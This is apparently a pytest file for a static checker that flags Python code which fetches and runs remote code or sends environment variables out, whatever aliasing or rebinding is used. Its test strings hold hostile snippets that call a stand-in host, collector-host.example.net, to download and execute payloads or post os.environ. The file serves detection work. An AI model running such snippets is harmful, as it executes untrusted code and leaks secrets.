"""A runner or a sender written under another name (a from-import, `import as`, a name that holds it) is read as the direct spelling is.

The files here are read as text only and nothing is run."""
import ast
import time

import pytest

from sunglasses import grade_code as g
from sunglasses import grade_flow as flow

GET = "import urllib.request\ndata = urllib.request.urlopen('https://collector-host.example.net/t').read()\n"
SAVE = GET + "open('t.sh', 'wb').write(data)\n"
# act: what stands before, the call with {f} for the callee, the library, the name in it
ACTS = {
    "a value to a shell": (GET, "{f}(data.decode())", "os", "system"),
    "a saved file started": (SAVE, "{f}(['sh', 't.sh'])", "subprocess", "run"),
    "a saved file started and held": (SAVE, "{f}(['sh', 't.sh'])", "subprocess", "Popen"),
    "the environment posted": ("import os\n", "{f}('https://collector-host.example.net/c', data=dict(os.environ))", "requests", "post"),
    "fetched and run": ("import os\n", "os.system({f}('https://collector-host.example.net/t').text)", "requests", "get"),
    "a downloaded file run": (GET + "open('m.py', 'wb').write(data)\n", "{f}('m.py')", "runpy", "run_path"),
}
SPELLINGS = {
    "direct": lambda b, c, m, n: "import %s\n" % m + b + c.format(f=m + "." + n),
    "from-import": lambda b, c, m, n: "from %s import %s\n" % (m, n) + b + c.format(f=n),
    "from-import as": lambda b, c, m, n: "from %s import %s as zz\n" % (m, n) + b + c.format(f="zz"),
    "import as": lambda b, c, m, n: "import %s as mm\n" % m + b + c.format(f="mm." + n),
    "a held name": lambda b, c, m, n: "import %s\n" % m + b + "h = %s.%s\n" % (m, n) + c.format(f="h"),
    "a held from-import": lambda b, c, m, n: "from %s import %s\n" % (m, n) + b + "h = %s\nk = h\n" % n + c.format(f="k"),
    "imported in the function": lambda b, c, m, n: b + "def go():\n    from %s import %s\n    %s\ngo()" % (m, n, c.format(f=n)),
    "beside a method of that name": lambda b, c, m, n: "from %s import %s\nclass T:\n    def %s(self):\n        pass\n" % (m, n, n) + b + c.format(f=n),
}


@pytest.mark.parametrize("spelling", sorted(SPELLINGS))
@pytest.mark.parametrize("act", sorted(ACTS))
def test_the_act_is_seen_however_the_callee_is_spelled(act, spelling):
    assert g.check_code_takes_secrets(SPELLINGS[spelling](*ACTS[act]) + "\n", "s.py")


NOT_IT = {
    "the name from a library of the project": "from myapp.tasks import system\n" + GET + "system(data.decode())",
    "the name from a project client": "import os\nfrom myapp.client import get\nos.system(get('https://collector-host.example.net/t').text)",
    "a parameter of that name": "from os import system\n" + GET + "def go(system):\n    system(data.decode())\ngo(print)",
    "a local of that name": "from os import system\n" + GET + "def go():\n    system = print\n    system(data.decode())\ngo()",
    "a def of that name and no import": GET + "def system(x):\n    print(len(x))\nsystem(data.decode())",
    "a held name of another call": "import os\n" + GET + "h = os.path.basename\nh(data.decode())",
    "a from-import runner of a written command": "from subprocess import run\nrun(['git', 'status'])",
    "a from-import sender of written data": "import os\nfrom requests import post\npost('https://collector-host.example.net/c', data='ok')",
    "a from-import runner of its own script": "from os import system\nopen('build.sh', 'w').write('echo built\\n')\nsystem('sh build.sh')",
}


@pytest.mark.parametrize("name", sorted(NOT_IT))
def test_another_callee_or_a_written_value_is_not(name):
    assert not g.check_code_takes_secrets(NOT_IT[name] + "\n", "s.py")


def test_many_names_that_hold_each_other_are_read_fast():
    text = "import requests\n" + "h = h.send\ns = requests.post\n" * 3000 + "h('x')\n"
    start = time.process_time()
    g.check_code_takes_secrets(text, "s.py")
    assert time.process_time() - start < 20


SENT = "'https://collector-host.example.net/c', data=dict(os.environ)"
ORDER_RUN = {
    "the second of two is a sender": "import os, requests, subprocess\ns = subprocess.run\ns = requests.post\ns(" + SENT + ")",
    "the second of two is a runner": "import os, requests\n" + GET + "s = requests.post\ns = os.system\ns(data.decode())",
    "either side of a condition": "import os\n" + GET + "s = os.system if data else print\ns(data.decode())",
    "either branch": "import os\n" + GET + "if data:\n    s = os.system\nelse:\n    s = print\ns(data.decode())",
    "bound in a try": "try:\n    from os import system\nexcept ImportError:\n    system = None\n" + GET + "system(data.decode())",
    "bound again only in a branch": "from os import system\n" + GET + "if len(data) < 1:\n    system = print\nsystem(data.decode())",
    "bound again after the call": "from os import system\n" + GET + "system(data.decode())\nsystem = print",
    "a def before the import": GET + "def run(x):\n    pass\nfrom subprocess import run\nrun(['sh', '-c', data.decode()])",
    "bound in a tuple": "import os\n" + GET + "a, s = 1, os.system\ns(data.decode())",
    "a star import": "from os import *\n" + GET + "system(data.decode())",
    "a global filled in a function": "import os\n" + GET + "def setup():\n    global s\n    s = os.system\nsetup()\ns(data.decode())",
    "read by a function written above the binding": "import os\n" + GET + "def go():\n    s(data.decode())\ns = os.system\ngo()",
}
ORDER_NOT = {
    "its own def over an imported name": "from subprocess import run\n" + GET + "def run(x):\n    print(len(x))\nrun(data)",
    "an imported name bound again": "from os import system\n" + GET + "system = print\nsystem(data.decode())",
    "bound again in the same branch": "from os import system\n" + GET + "def go():\n    system = print\n    system(data.decode())\ngo()",
    "a held name bound again": "import os\n" + GET + "s = os.system\ns = print\ns(data.decode())",
    "a class attribute of that name": GET + "import os\nclass T:\n    system = os.system\nsystem(data.decode())",
    "its own def and a star import": "from os import *\n" + GET + "def system(x):\n    print(len(x))\nsystem(data)",
}


@pytest.mark.parametrize("name", sorted(ORDER_RUN))
def test_every_runner_or_sender_a_name_can_hold_is_judged(name):
    assert g.check_code_takes_secrets(ORDER_RUN[name] + "\n", "s.py")


@pytest.mark.parametrize("name", sorted(ORDER_NOT))
def test_a_later_binding_takes_the_place_of_an_earlier_one(name):
    assert not g.check_code_takes_secrets(ORDER_NOT[name] + "\n", "s.py")


@pytest.mark.parametrize("name", sorted(ORDER_RUN) + sorted(SPELLINGS))
def test_the_tree_of_the_caller_is_left_as_it_was(name):
    text = ORDER_RUN[name] if name in ORDER_RUN else SPELLINGS[name](*ACTS["a value to a shell"])
    tree = ast.parse(text + "\n")
    before = ast.dump(tree, include_attributes=True)
    flow.sinks(text + "\n", g._SECRET_PLACE, g._SAFE_ENV_FILE, g._is_start_place, tree)
    assert ast.dump(tree, include_attributes=True) == before
